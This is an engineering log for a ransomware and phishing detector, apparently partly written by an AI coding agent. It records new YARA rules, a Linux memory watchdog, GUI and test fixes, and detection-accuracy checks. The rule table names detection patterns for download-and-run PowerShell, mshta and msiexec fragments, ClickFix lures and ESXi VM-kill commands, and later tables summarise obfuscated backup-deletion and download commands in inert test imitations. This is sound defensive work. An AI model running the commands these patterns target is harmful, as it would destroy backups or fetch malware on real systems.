Linux 3.9 2,910 passed, 19 skipped; Linux 3.12, 3.13 and 3.14 2,916 and 13; macOS 3.12
2,844 and 85; macOS 3.9 2,838 and 91; Windows 3.12 2,793 and 136; Windows 3.9 2,787 and
142. The coverage job: 2,922 passed, 11 skipped; 95.25% combined (gate 85%). The
regression-corpus job: 30 passed.


### Part 5.10: YARA rules for current phishing delivery and ESXi extortion, B1 (branch `dev/5.10-yara-rules-claude-duet`, Claude Duet test run)

Owner's request for B1: decision 6, second answer ("all of it", 2026-12-09), and on
2026-12-11 "don't postpone" 5.10. Branch cut from the 5.9 branch (`203e81a`); draft PR
with the 5.9 branch as base (#97). Six new public rules, appended under a `B1 (part 5.10`
header to two existing files, so `rules/` keeps five files (23 public and 2 private
rules before, 29 and 2 after). No weight, threshold, indicator, layer or inspection
limit changed; the YARA weights (`W_YARA`, `W_YARA_EXTRA`) score the new matches as
they score any rule of the same severity.

| Rule | File | Severity | Fires on | Does not fire on |
|---|---|---|---|---|
| `ClickFix_Paste_And_Run_Lure` (T1204.004) | `delivery_techniques.yar` | high | a page that writes to the clipboard, holds a command that fetches or decodes something (`iex`/`iwr`/`irm`, `DownloadString`, `mshta http`, `powershell -enc`, `msiexec http`) and tells the reader to press Win+R or Win+X or use the Run dialog | an install page that copies a download one-liner with no Run-dialog step; a help page with Win+R and a copy button for `ipconfig /flushdns`; an article that describes the lure and copies nothing |
| `Internet_Shortcut_Remote_Payload` (T1204.002) | `delivery_techniques.yar` | high | an `[InternetShortcut]` whose `URL` is a remote `file://` or UNC path or an `http(s)` link ending in a program or script extension, or whose `IconFile` is on a remote share | a shortcut to a web page; to a local `file:///` document; to `setup.exe.html` |
| `Search_MS_Remote_WebDAV_Location` (T1204.002) | `delivery_techniques.yar` | high | a `search-ms:` or `search:` link whose `crumb=location:` is a WebDAV share (`@SSL`, `@port`, `DavWWWRoot`) or an `http(s)` address | a saved search on a local folder; a search on an intranet SMB share |
| `MSC_Console_Runs_Script_Or_Command` (T1218.014) | `delivery_techniques.yar` | high | an `.msc` console (`<MMC_ConsoleFile` in the first 1 KB) that loads `apds.dll` or holds `javascript:`, or has a command-line task that starts a script host which fetches or decodes something | a console with snap-ins only; command-line tasks `cmd /c gpupdate /force` and `powershell -File C:\Scripts\report.ps1` |
| `ESXi_VM_Shutdown_Before_Encryption` (T1486) | `ransomware_behaviour.yar` | high | `esxcli vm process kill` or `vim-cmd vmsvc/power.off`, with a VM listing or VM disk files, and "encrypt" and a ransom contact (`.onion`, "ransom", "bitcoin", "Tox ID") | a patch script that powers off every VM; a backup script that powers them off and encrypts its copies with `gpg` |
| `Data_Theft_Extortion_Note` (T1657) | `ransomware_behaviour.yar` | medium | "we (have) downloaded/exfiltrated/stolen/copied", addressed to "your", a threat to publish, leak or sell, and an anonymous contact (a v3 `.onion` address, a Tox ID, qTox, Session ID) | a news article about a leak; an IT notice that "we have copied your files" with a helpdesk Session ID |

Inputs (all inert, synthetic): `tests/b1_examples.py`, 14 harmful examples (two or three per
rule), 14 benign examples and one near miss per rule (the first harmful example without one
part of its condition). Hosts are `.invalid` names or TEST-NET 203.0.113.0/24 addresses; the
one "program" is an ELF-shaped byte string with no code. No real sample was used or opened.

`tests/test_yara_b1_rules.py` (70 tests): each rule fires on its harmful examples, not on
its near miss, and no new rule fires on any benign example; a full scan (in this process,
LLM off) scores every harmful example `Medium` or higher with a `yara_match` and a
`complete` status; a full scan of every benign example and near miss gives the same
verdict, score, status and indicators with and without the B1 rules (a copy of `rules/`
cut at the B1 headers); the cut copy holds the 23 older public rules.

**Before and after, full scan** (Linux, Python 3.12.3; code at `203e81a`; YARA rules before:
the 5.9 branch's; after: this branch's). 552 files, built outside the repository: the
regression corpus (13), `fp_examples` (14), `sy_examples` (20), the B1 examples (34),
`tests/data` (3) and 468 benign files copied from the container with a fixed seed (HTML 32,
SVG 60, JavaScript 22, shell 40, XML 40, text 60, Python 60, the repository's `docs/*.md` 54,
PDF/Office/ZIP/gzip/EML 40, ELF programs 60). Verdict, risk, status, indicators and YARA rules
compared file by file:

| Files | Changed |
|---|---|
| 538 (all but the B1 harmful examples) | none |
| 14 B1 harmful examples | 12 `Clean` 0 to `High` 65; `READ_ME.txt` and `leak_notice.html` `Clean` 0 to `Medium` 40; `fix-error.html` `High` 65 to `High` 73 (it already matched `LOLBin_Download_Command`; +8 for a second rule) |

12 of the 14 harmful examples were `Clean` before: no layer saw ClickFix pages, remote
`.url` shortcuts, `search-ms:` WebDAV links, `.msc` consoles, ESXi encryptors or
extortion-only notes. The `.url` and `.msc` extensions are not in `SUPPORTED_EXTENSIONS`,
so a folder scan does not pick such files up; the rules apply to `--scan-file`, the API,
archive members and mail attachments (adding the extensions would widen inspection
coverage and is left to the owner).

**False-positive sweep** (raw YARA, only the six new rules): 174,376 files in this container
(`/usr`, `/etc`, `/opt`, the project venv's packages, the main checkout without the new test
files, `/root/.local`): **0 matches**. An earlier sweep of the draft rules over 174,638 files
also gave 0.

**Limit:** these rules were written and checked against synthetic examples and benign files
only. They were not measured on real lures or real encryptors; that waits on
RELEASE_READINESS M1 in the isolated VM. Treat them as a starting point to tune on real
samples, as their header comment in `rules/` says.

| Run (worktree with no `.env`, LLM off, `xvfb-run`, GUI tests on) | Result |
|---|---|
| Full suite on `e61f277` (`--cov` on the code) | 2,879 passed, 105 skipped, 0 failed; 702 s; coverage 95.14% (gate 85%) |
| The 19 end-to-end tests again, after removing a `.env` that an earlier run's GUI test had left (see below) | 19 passed |
| Together | **2,898 passed, 86 skipped, 0 failed** (part 5.9's 2,828 and the 70 new tests; the 86 skips are part 5.7's) |
| `ruff check .` / `mypy` / bandit `-ll` (CI's paths) | clean / no issues in 99 files / no medium or high finding |

**Found while running the suite (not changed, no CR number yet):** with `RUN_GUI_TESTS=1`,
`tests/test_gui_smoke.py::test_full_gui_flow` followed by any other test in that file writes
a `.env` (`SCAN_DIRECTORIES`, `FILE_EXTENSIONS`, `SCAN_INTERVAL_HOURS`) next to the code: the
`app` fixture does not point `ENV_FILE` at a temporary file, and the next window saves the
scan settings it finds unsaved. The file then makes the 19 end-to-end tests skip in every
later run from that checkout. Part 5.9's suite run created it after its end-to-end tests had
run, so part 5.9's numbers stand; this part's first run skipped them, hence the rerun above.
A fix in the fixture is a test-only change, left to the owner.

### Part 5.11: should the largest modules be split, A4 (branch `dev/5.11-module-split-review-claude-duet`, Claude Duet test run)

Owner's word on 2026-12-11 to continue the remaining parts. The tracker's criterion for A4:
split the largest modules **only where Stage 3 shows a real cost**, with the behaviour
locked by tests and the corpus first. Result: **no split**. No code changed in this part.

What Stage 3 recorded (parts 3.8 to 3.11, this section): each of the four modules was read
in full. The findings were CR-33 (worker reply number checks), CR-34 (hash import and
start-up entry gaps) and CR-35 (deep MIME nesting), all fixed in Stage 4 (#77, #78) as
local changes with tests. None of them came from a module's size or layout, and no part
records a size, readability or complexity cost.

Measured now (branch head, after parts 5.1 to 5.10):

| Module | Lines at Stage 3 | Lines now | Branch coverage now | Functions over complexity 15 (CI limit 19) |
|---|---|---|---|---|
| `engine/workers.py` | 1,465 | 1,481 | 93% | `_worker_main` 19, `_step` 17, `check_reply` 16 |
| `detectors/container_extractor.py` | 1,172 | 1,417 | 92% | `_walk_7z` 19 |
| `RansomwareScanner.py` | 1,139 | 1,271 | not in the coverage report (the CLI runs as a script) | `_scan_or_schedule` 19, `_protection_command` 18 |
| `detectors/mail_analyzer.py` | 1,079 | 1,133 | 96% | `_embedded_msg_to_eml` 17 |

- `ruff`'s McCabe limit (19) is enforced in CI and no function in the repository passes it.
  At a limit of 15, 18 functions outside the tests pass it, 7 of them in these modules;
  at 12, 45 (tests not counted). Complexity sits in a few dispatch functions, not in the size of the files.
- 17 commits changed these four files between the Stage 3 reads and main `83ee95c`,
  among them the Stage 4 fixes and the tar and gzip support (part 5.1, +245 lines in
  `container_extractor.py`); each stayed inside one module. No commit in parts 5.7 to 5.10
  touched them.
- A split would move about 5,300 lines without fixing a recorded problem, would change
  import paths that tests and the frozen builds use, and would make every later diff in
  these areas harder to review.

Where a split would start if a later review records a cost: the per-format walkers of
`container_extractor.py` (`_walk_7z`, `_walk_pkg`, the tar and image walkers), which grow
with every new format, and the platform process code of `engine/workers.py` (macOS
descendants, POSIX process groups, Windows Job Objects), as the tracker's A4 entry names.

| Run | Result |
|---|---|
| Code change | none (documentation only) |
| Suite | not rerun: no code or test changed since part 5.10 (2,898 passed, 86 skipped, 0 failed) |

**CI on draft PR #97 (part 5.10, head `2608bf7`):** 14 of 14 checks green on the first
attempt. Linux 3.9 2,980 passed, 19 skipped; Linux 3.12, 3.13 and 3.14 2,986 and 13; macOS
3.12 2,914 and 85; macOS 3.9 2,908 and 91; Windows 3.12 2,863 and 136; Windows 3.9 2,857 and
142 (each 70 more than on #96: the B1 tests). The coverage job: 2,992 passed, 11 skipped;
95.25% combined (gate 85%). The regression-corpus job: 30 passed.

**CI on draft PR #98 (part 5.11, head `705505d`):** 14 of 14 checks green.

### Part 5.12, C3: one memory limit for the worker and its helpers on Linux, PR-M1 option C (branch `dev/5.12-linux-memory-cap-claude-duet`, draft PR #99, Claude Duet test run)

Decision 7 (owner's word, 2026-12-11): fix C3. Before: on Linux each process had its own
RLIMIT_AS, so a worker and the helper programs it starts (7-Zip, unar, pdftoppm,
Tesseract, box-js) could together use several times `WORKER_MEMORY_MB`; Windows (Job
Object) and macOS (watchdog with tracked helpers) already shared one limit.

Approach: the parent's watchdog, which ran on macOS only, now runs on Linux too. Four times
a second it reads, from one pass over `/proc/<pid>/stat`, the resident memory of every
process group; each worker leads its own group (`setpgid(0, 0)`, L-E5) and its helpers
inherit it, so the group's total is the worker's plus its helpers'. A group over the limit
is stopped the way a timed-out worker is (`killpg`), and the file ends as `scan_failed`
with a `MemoryError` reason. RLIMIT_AS stays inside each process. Chosen over a per-worker
cgroup v2 `memory.max`, which needs a delegated, writable cgroup that an unprivileged
desktop process or most containers do not have, and would still need this watchdog as a
fallback; the Docker and Kubernetes deployments keep their container limit on top.

| Check | Result |
|---|---|
| Real, Linux (`test_linux_worker_and_helper_share_one_memory_limit`): worker holds 256 MB, its inert helper grows to 768 MB, limit 1024 MB (each process under its own RLIMIT_AS) | before: neither is stopped; the scan would run to its time limit. After: `MemoryError: the worker used ... MB` in under 45 s, the helper is gone |
| Real, Linux (`test_linux_helpers_starting_beside_a_large_worker_do_not_stop_it`): worker holds 1 GB (limit 2048 MB) and starts short helpers for 3 s | scan completes, `Clean` |
| Why the group must be over the limit on two reads in a row before it is stopped (`GROUP_SAMPLES = 2`): a process holding 1 GB started `/bin/true` in a loop while `/proc` was read without pause | Python 3.12.3: 4 of 7,269 reads (0.06%) counted the 1 GB twice (a just-forked child shares the parent's pages until `exec`); the highest read was 2,084 MB. Python 3.13: none. A single high read is ignored; the worker alone over the limit is still stopped at once |
| Cost of one pass over `/proc` (this container) | 0.48 ms with 90 processes; 3.15 ms with 499. One pass serves every worker checked in the same 0.125 s |
| Unit tests (fake `/proc`, fake readers) | group totals with odd process names, short, vanished and non-numeric entries; stopped on the second high read, not the first; one high read followed by a normal one resets; worker alone over: at once, no `/proc` pass; unknown group (before ready): worker only; one pass for two workers; a macOS tracker is used instead of the group; Linux, macOS and Windows reader choice |
| Regression corpus, helper clean-up and escaped-helper tests | 27 passed, 2 skipped (macOS only) |
| `test_memory_limit_stops_runaway_allocation` (deselected in the suite command) run alone | passed |

| Run (worktree with no `.env`, LLM off, `xvfb-run`, GUI tests on) | Result |
|---|---|
| Full suite on the branch (`--cov` on the code) | **2,909 passed, 86 skipped, 0 failed**; 799 s; coverage 95.15% (`engine/workers.py` 94%). Part 5.10's 2,898 and 11 new tests |
| `ruff check .` / `mypy` / bandit `-ll` (CI's paths) | clean / no issues in 99 files / no medium or high finding |
| CI on draft PR #99, first run (`79bea17`) | 12/14 green, including regression corpus and all four Linux jobs; both Windows jobs failed on one test only: the fake-`/proc` parser test called `os.sysconf`, which Windows lacks. Fixed by passing the page size in the test (`linux_group_rss(page=...)`); product code on Linux unchanged |

| CI on draft PR #99, second run (`a9392cb`) | 14/14 green after one re-run of macOS 3.9: its first try failed `test_a_stall_the_worker_cannot_bound_keeps_the_static_verdict[redirects]` at 10.25 s against a 10 s wall-clock bound; the re-run passed (part 5.12b fixes the bound) |

Not changed: weights, thresholds, YARA rules, the result schema, Windows and macOS.
Remaining (as on macOS): a helper that leaves the worker's process group is neither counted
nor stopped (L-E5; none of the bundled helpers does), and memory can pass the limit for up
to two reads (about 0.5 s) before the group is stopped. The behaviour change of part 25
now applies on Linux too: a file whose helpers legitimately need much memory (a large
7-Zip extraction, OCR) can end as `scan_failed` with a memory reason.

### Part 5.12b: sandbox stall test timing (branch `dev/5.12b-sandbox-stall-timing-claude-duet`, draft PR #100, Claude Duet test run)

Owner's word (2026-12-12): fix the timing failure seen on #99's macOS 3.9 job.
`test_a_stall_the_worker_cannot_bound_keeps_the_static_verdict` asserted that the whole
`scan_isolated` call took under `4 + 6` s. That call starts a worker process, waits for it
to be ready, hands it the file, stops it at the 4 s limit and shuts the pool down; only the
middle part is what the test is about. On a slow macOS runner the rest took over 6 s.

The test now asserts the result's `scan_duration_ms` (measured by the parent from the
hand-off to the stop) under 6,000 ms, and the whole call under 14 s, which only guards
against a stop or shutdown that hangs. The first is stricter than before for the bound
the test checks; nothing is skipped.

| Run | Result |
|---|---|
| Probe, all four stall kinds (Linux, this container) | `scan_duration_ms` 4,026 to 4,027; whole call 6.71 to 6.80 s |
| `tests/test_sandbox_provisional.py`, twice | 52 passed, 52 passed |
| Product code | unchanged |

**CI on draft PR #100 (part 5.12b, head `442e76b`):** 14 of 14 checks green.

### Part 5.12c: GUI tests leave no .env next to the code (branch `dev/5.12c-gui-test-env-cleanup-claude-duet`, draft PR #101, Claude Duet test run)

Owner's word (2026-12-12): make the GUI smoke test clean up after itself. The app saves
its scan folders, file types and interval to `ENV_FILE` (M28), the `.env` next to the
code. `tests/test_gui_smoke.py` built the app without redirecting it, and so did
`.github/desktop/gui_tour.py`, which `tests/test_gui_tour.py` and the desktop workflow
run: after a run with `RUN_GUI_TESTS=1` the checkout held a `.env`, and later runs from
it skipped the end-to-end tests (part 5.8 guard).

Fix: the smoke test's `app` fixture and the tour point the `ENV_FILE` of every loaded GUI
module (`gui`, `aegis_gui.*`) at their own temporary folder; the tour restores the old
values when it ends. An autouse fixture in the smoke test, and the tour test, assert that
the `.env` next to the code is not created, changed or deleted.

| Run | Result |
|---|---|
| Smoke tests, with the old fixture | the new check fails (a `.env` is created) |
| Smoke tests, fixed, no `.env` before | 5 passed, no `.env` after |
| Smoke tests, fixed, a `.env` already there (one harmless line) | 5 passed, same SHA-256 before and after |
| Smoke and tour tests together, old tour | tour test fails on the new check, `.env` created |
| Smoke and tour tests together, fixed | 11 passed, no `.env` |
| Full suite (worktree with no `.env`, `xvfb-run`, GUI tests on), with a plugin that stops the run if a `.env` appears after any test | **2,927 passed, 86 skipped, 0 failed**; no `.env` appeared |
| `ruff check` on the changed files | clean |
| Product code | unchanged |

**CI on draft PR #101 (part 5.12c, head `d5a2a31`):** 14 of 14 checks green.

### Part 5.12d: Kubernetes rows brought in line with sections 32 to 36 (branch `dev/5.12d-kubernetes-docs-claude-duet`, draft PR #102, Claude Duet test run)

Docs only. Section 2's Kubernetes rows, the FINDINGS_REGISTER Kubernetes limits and the
K8S-1, RV-11 and K8S-R3 rows, DEPLOYMENT, README and architecture/README still said the
deployment had not been run on a cluster. They now point to sections 32 to 36. Left
pending: managed clusters (EKS, GKE, AKS), other network plugins and CSI drivers, and
the image's `find` on its own: the analysis start command is
`find /tmp ... -delete; exec python -m api.server`, so a Ready Pod shows `sh` ran but
not that `find` exists.


## 40. Desktop app redesign (2026-12-22, this Mac and GitHub-hosted runners)

Branch `feat/gui-redesign` from `main` at `bbcd6f9`, pull request #159. The window and
its tests change; detection, scoring, rules, reports and the command line do not. Local
runs: macOS 27.3 arm64, Python 3.14.2, dark mode.

| Check | Revision | Result |
|---|---|---|
| Safe suite (project map, section 6; no window) | `4bab957` | **3,934 passed, 48 skipped, 0 failed** (854 s); 4 deselected and the fuzz file left out, as the project map says |
| Window tests, `RUN_GUI_TESTS=1`: `tests/test_gui_smoke.py` (12), `test_gui_tour.py`, `test_gui_delivery.py`; with `test_windows_cfa_check.py` | content of `4bab957` | 29 passed |
| ruff, mypy (136 files), bandit as CI runs it | `4bab957` | clean |
| `mypy --strict`, counted as CI does | `4bab957` | 642 (`aegis_gui` 208); it was 848 (414). The baseline is 643 |
| `desktop-platforms` workflow, [run 50937748074](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/50937748074): window tests, then the tour of every page, closed and unfolded, at 100, 125 and 150 %; host protection; the Windows program | `4bab957` | 7 of 7 jobs passed. Linux, Windows and macOS: 12 window tests and 45 pictures each, every verdict as expected, no label cut off in a window of at least the app's minimum size |
| Every call the old window made to the scanner, the quarantine, the decoy files, the delivery queue, the schedule and the settings | `0696bef` against `bbcd6f9` | all still made; what is gone is layout, and the "Reload" buttons of Logs and Reports (both pages load when they are opened) |
| Does the layout settle? 1,254 combinations of page or result, folded and unfolded, window size, 100, 125 and 150 %, and a wide font | `4bab957` | all of them, in 6 rounds or fewer |
| Time to open a result, this Mac | `bbcd6f9` / `4bab957` | 1.04 to 1.13 s / 0.22 to 0.35 s |
| CI on the pull request | `4bab957` | 15 of 15 checks passed: the test suite on Ubuntu, Windows and macOS, quality, docker. The macOS jobs were queued again, because GitHub had no free runner |

New regression tests, each seen failing without the change it covers:

- a name with a right-to-left mark in the quarantine list (L-E9; `main` has the fault too);
- a long file name keeps its end in the results table;
- a scroll bar is there only when something is out of sight;
- light and dark while the app runs;
- a damaged newest report does not keep the app from starting (`main` was not affected:
  an early version of the new window was);
- a text is fitted once for each size it gets;
- the Controlled Folder Access check when the protection starts during its clean-up.

**Three faults the desktop check found, all in this branch or in the check itself:**

1. macOS: at `0696bef` the first window test never ended, and the job was cancelled at its
   30-minute limit ([run 50926407929](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/50926407929)). The same window code hung again at
   `4f1e9e7`, which prints the place ([run 50932186771](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/50932186771), fourth attempt):
   Tk's `update()` did not return while the window of a result opened. There each wrapped
   text was fitted in the middle of every layout, and each fit laid the window out again (44
   changes for one label, 19,000 calls for one result). Since `e4dbffe` all texts are fitted
   together once the layout is done, and the same tests pass on the same runner image
   ([run 50933928945](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/50933928945), and the run in the table). It never hung on the
   development Mac, where such a window only took 2.4 s to open.
2. Windows, found at `e4dbffe` by the new test: a page that was not shown yet was as wide
   as its texts, and the texts were fitted to it, so each fit made the next one smaller
   (28 times in half a second). Fixed in `5c92a0c`; it happened on this Mac too, 7 times.
3. Windows, once: Controlled Folder Access started between the test program's write and
   the script's removal of that file, Windows refused the removal, and the check died on a
   protection that works. Fixed in the script (`4bab957`).

A window that hangs now ends the window tests after 4 minutes and the tour after 7, with
the stack of every thread.

CR-39: before the fix the tour, run on this Mac, saved another application's dark window
in place of the app. Those pictures were deleted at once and none left the machine. After
it, 15 pictures, all of the app's own window.

Not checked: a person using the window on Windows or Linux, screen readers, and more than
one display. The runners' screens for Windows and macOS (1024 x 768) are smaller than the
window's minimum at 125 and 150 %. There, at 150 % on macOS only, 16 field names were cut
off (14 on "Alerts & cloud", 2 on Settings); customtkinter never scales on macOS by itself.


## 41. Detection accuracy (2026-12-22, this Mac)

Branch `feat/detection-accuracy`, from `feat/gui-redesign` at `11533e0`. macOS 27.3 arm64,
Python 3.14.2; VirusTotal, the language model and the sandbox off. No malware was used,
opened or downloaded. Two sets, scanned with the code before (`11533e0`) and after:

- **Imitations:** about 400 generated, inert files that show one known technique each
  (hosts end in `.invalid` or are 203.0.113.0/24; the "programs" hold no code), with
  harmless look-alikes beside them.
- **Ordinary files:** 15,932 files that were already on this Mac: programs, packages and
  system files, a fixed sample by type (at most 700 of one type, under 6 MB). No personal
  folder was read. Before any change 167 of them were `Medium` or higher.

These numbers say whether a technique is seen and whether an ordinary file raises an
alarm. They are **not** a detection rate: that needs real samples in the isolated machine
(`docs/DATASET_PLAN.md`).

### CR-40: which files are scanned

| Check | Before | After |
|---|---|---|
| Files taken from a Homebrew installation of 150,300 files | 20,343 | 21,324 (946 of the new ones are shell scripts) |
| Time to choose them there | 0.04 s | 13.7 s, once, with a cold cache; about 0.1 ms a file |
| Files taken from 454,057 files of `/Applications` | 41,311 | 41,891 |
| `invoice.lnk`, `invoice.url`, `invoice.msc`, `update.dat` (a program), `worker` (an ELF file) in a scanned or watched folder | not scanned | scanned |
| A list of types saved by 4.7, 4.8 or 4.9 without a choice | stays short for ever | gets the types added since |

### CR-41: a double extension on a loose file

| File in a scanned folder | Before | After |
|---|---|---|
| `invoice.pdf.exe`, `invoice.pdf.scr`, `video.mp4.exe`, `cv.doc.com`, `bill.pdf.pif`, `invoice.pdf`, 80 spaces, `.exe` | `Clean` 0 or `Low` 10 (the test program's malformed header) | `High` 60 |
| `statement.docx.js`, `photo.jpg.vbs`, `report.pdf.hta`, `contract.pdf.bat`, `payslip.xlsx.cmd` | `Clean` 0 | `High` 60 |
| `Aspose.Pdf.dll` in a ZIP or a message | lure name (60 points) | not a lure |
| `setup-1.2.exe`, `jquery.min.js`, `page.html.js`, `report.pdf.lnk`, `www.example.com` | nothing | nothing |

Names of 1,051,609 files in program, package and system folders of this Mac: the archive's
rule matched 4 before (three .NET libraries and one Java library); now it matches 1, and
the rule for loose files matches none. The price: a script that
somebody named `convert.pdf.js` now reads `High` too.

### CR-42 to CR-45: what a document carries and does

| Imitation | Before | After |
|---|---|---|
| Word file with a packed `invoice.exe`; `invoice.js`; `invoice.pdf.lnk` | `Clean` 0 | `High` 60; `Critical` 100; `Critical` 100 |
| `.doc`, `.xls`, `.ppt` and RTF file with a packed program | `Clean` 0 | `High` 60 or more |
| RTF file with an Equation object, spaces between the digits | `Clean` 0 | `Critical` 90 |
| `.xlsx` with an Equation object that holds code | `Clean` 0 | `Critical` 90 |
| PDF with an attached `invoice.exe` | `Clean` 0 | `High` 60 |
| PDF that starts `cmd.exe` when it is opened | `Medium` 40 | `Critical` 100 |
| PDF whose script saves its attachment and opens it | `Medium` 40 | `Critical` 85 |
| PDF that reaches for a Windows share when it is opened | `Clean` 0 | `High` 70 |
| Word file with a packed PDF or text file; PDF e-invoice with its XML; PDF form with number fields; 30 charts in a presentation | `Clean` 0, `complete` | the same |

The 15,932 ordinary files: no file changed its points, verdict or status, and the scan took
as long as before (about 150 s). 1,446 of them are Office, RTF or PDF documents, and the new
reader costs 1 s for all of them together. **Limit of this check:** none of those 1,446 has
a file packed inside, so how often an ordinary company document carries a script or a
program is not measured. A PDF of 300 pages with 6,000 links in compressed streams takes
0.2 s, as long as reading its text.

The RTF reader gives the same bytes as `oletools` on 6,000 objects hidden with random
tricks, and 10 MB of hostile text takes it under 3 s (its time grows with the length; the
reference reader's grows faster).

Not read: file links in legacy objects (a workbook linked from a file server is ordinary),
scripts in XFA forms, and objects in the single-file XML and MHTML forms of Word.
(CR-110 and CR-113 read the last two.)

### CR-46: commands in Office documents without a macro

| Imitation | Before | After |
|---|---|---|
| Word file with a DDE field that starts `cmd.exe`, in 18 spellings | `Clean` 0 | `High` 70 |
| the same field in a header, footer or note, in a `.doc` file, in an RTF file (9 spellings), in a document inside the document | not looked at | `High` 70 |
| `.xlsx`, `.xlsb` and `.xls` with a DDE link to `cmd`, `mshta`, or a path that climbs to `cmd.exe` | `Clean` 0 (`.xlsx`) | `High` 70 |
| ribbon that loads a document from an address | `Clean` 0 | `High` 70 |
| DDE to Excel, RSLinx or a price feed; text about DDE; page numbers, contents, mail merge; a logo from the file server | `Clean` 0, `complete` | the same |

"Before" was measured with `dde.docx`, `ddelink.xlsx` and `customui.docx` of the imitation
set; for the other rows the code had no reader. The 15,932 ordinary files: no file changed
its points, verdict or status. Every Word file is now opened for its fields; one that starts
nothing leaves no entry in the result.

Not read: DDE in Word 2003 XML (since CR-113 it is) and MHTML files, and a program name that only a document
property gives is reported as "put together by other fields", not by its name.

**Found by CI on `2318521` and corrected.** Three patterns of the new readers were slow on hostile
text, and one of them had no upper bound: the pattern that finds the first element of an XML
part took twice as long with each further `<?...?>` before it (22 of them 0.3 s, 40 would have
taken a day), so a prepared Word file could have held a scan until its time limit. All of
them are linear now (1 MB of `<?a?>` 0.03 s). `tests/test_regex_guard.py` did not try that
shape; it now repeats every repeated group of every detector pattern. Two of the new tests
expected things of this Mac (poppler for OCR, names that keep their case), and one unused
comment raised the strict-typing count by 1.

### CR-47: scripts that hide their commands

One command that deletes the backups, or one that downloads and starts a program, in 45
spellings; each file is scanned by the whole scanner, with `11533e0` and with this change:

| Imitation | Before | After |
|---|---|---|
| batch, 15 files: carets, quotes, variables, substrings, replaced junk, `goto` order, delayed expansion, loops, zero bytes, a false two-byte mark | 12 `Clean`, 1 `Low`, 2 `Critical` | 14 `Critical`, 1 `High` |
| PowerShell, 18 files: joined, formatted, split, reversed and XORed texts, aliases, gzip, hexadecimal, every fifth character, short forms of `-EncodedCommand`, a program, shellcode | 6 `Clean`, 8 `Low`, 1 `Medium`, 3 `High` | 12 `Critical`, 6 `High` |
| JScript, 6 files: names in pieces, junk, letters as `\x57`, sums of codes, reversed, an array | 2 `Clean`, 2 `Low`, 2 `High` | 6 `Critical` |
| VBScript, 6 files: `Chr` sums, a text built line by line, `Replace`, `StrReverse`, numbers plus 7, a class number for the object | 3 `Clean`, 1 `Low`, 2 `High` | 6 `Critical` |
| ordinary scripts, 6 files: a build script, a report with `-f` and `-join`, a file list, a web page's script, a row of numbers, a picture in base64 | `Clean` 0 | the same |

One of the 45 is the plain batch command, `Critical` before and after.

The 15,932 ordinary files (875 of them scripts): no new finding, no status changed. Three
JavaScript files went from `Low` 20 to `Clean`, because their joined texts no longer count as
layers of encoding.

| Check | Result |
|---|---|
| 140,000 random texts through every reader and the analyser | no exception, the slowest 0.16 s |
| 46 texts of 5 MB made to be slow | the slowest 18.5 s; the limit of a scan is 300 s |
| memory for such texts | at most 1.2 GB (0.45 GB before) for those that were measured one by one; a worker may use 2 GB. An early version needed 2.6 GB and was changed. **Corrected with CR-48:** one of the 46, full of packed texts that unpack to a thousand times their size, had not been measured by itself and needed 3.6 GB |
| the 875 ordinary scripts, script layer alone | 22.6 s (17 s before); the slowest file, 1.7 MB, 4.8 s (2.9 s before) |

Not read: values that depend on the running system (`%RANDOM%`, the date), data encrypted with
AES or fetched later, and texts that pass through a function of the script itself (the string
tables of JavaScript obfuscators). The optional emulation covers a part of the last kind.

### CR-48: what the commands of a script are told

Each file is scanned by the whole scanner, with `c9c0d4f` (CR-47) and with this change. The
harmful ones are 71 scripts of the imitation set and 90 commands as public lists of
techniques (MITRE ATT&CK, LOLBAS) write them; none was run.

| Harmful commands | Before | After |
|---|---|---|
| backups, restore points, start-up repair: 38 | 13 `Clean`, 1 `Medium`, 2 `High`, 22 `Critical` | 1 `Clean`, 2 `Medium`, 11 `High`, 24 `Critical` |
| Defender, firewall, User Account Control, logs: 36 | 26 `Clean`, 2 `Low`, 2 `Medium`, 2 `High`, 4 `Critical` | 16 `Medium`, 16 `High`, 4 `Critical` |
| download and start, a command line for a server: 63 | 23 `Clean`, 15 `Low`, 1 `Medium`, 8 `High`, 16 `Critical` | 7 `Low`, 2 `Medium`, 37 `High`, 17 `Critical` |
| passwords: 7 | 6 `Clean`, 1 `Low` | 4 `Medium`, 3 `High` |
| starting again at logon or on an event: 10 | 7 `Clean`, 3 `Medium` | 10 `Medium` |
| encryption with ordinary tools: 7 | 5 `Clean`, 1 `High`, 1 `Critical` | 3 `Clean`, 3 `High`, 1 `Critical` |
| **all 161** | 80 `Clean`, 18 `Low`, 7 `Medium`, 13 `High`, 43 `Critical` | 4 `Clean`, 7 `Low`, 34 `Medium`, 70 `High`, 46 `Critical` |

| Ordinary scripts, 61 | Before | After |
|---|---|---|
| a backup rotation; dropping the oldest shadow copy; a server backup with `-keepVersions`; a script that switches Defender on | `Critical` 100 | `Clean` 0 |
| more room for shadow copies (2) | `Critical` 90 | `Clean` 0 |
| start-up repair off, a partition resized, start-up repair on | `High` 65 | `Clean` 0 |
| removing a scheduled task at uninstallation | `Medium` 25 | `Clean` 0 |
| the other 53 | 41 `Clean`, 12 `Low` | 42 `Clean`, 11 `Low` |

Still `Clean`: BitLocker (2) and RAR with a password, which wait for the item on encryption
with ordinary tools, and `tmutil disable` alone, which is an ordinary setting. Still `Low`: a
download by a tool of Windows with nothing that starts the file (6), and a loader whose data
is no real program.

| Check | Result |
|---|---|
| the 15,932 ordinary files | no file changed its points, verdict, status or findings |
| 26,229 scripts of the software installed on this Mac (25,034 JavaScript, 1,042 shell, 153 Windows), script layer alone | none reaches 25 points that did not before; five do, before and after (Playwright's scripts that download a browser and start its installer). One JavaScript file, which does call `curl`, went from 0 to 20 points. The layer takes a third longer: 0.07 s a script, the slowest 13 s |
| 130,000 random texts of command words and packed data | no exception, the slowest 0.44 s; a search that is skipped because a word is missing never hid a finding |
| 126 texts of 5 MB made to be slow or large, each in a process of its own, four at a time | the slowest 30 s, and the limit of a scan is 300 s; at most 1.1 GB of memory, and a worker may use 2 GB |
| a script with 110,000 different addresses | 47 s before, under 2 s now |
| the test suite on this Mac | 4,795 passed, 48 skipped (other systems, or tools that are not installed). Left out, as always on this Mac: `tests/test_fuzz_parsers.py`, the test that uses up the memory, and three that need `/tmp`; CI runs them |
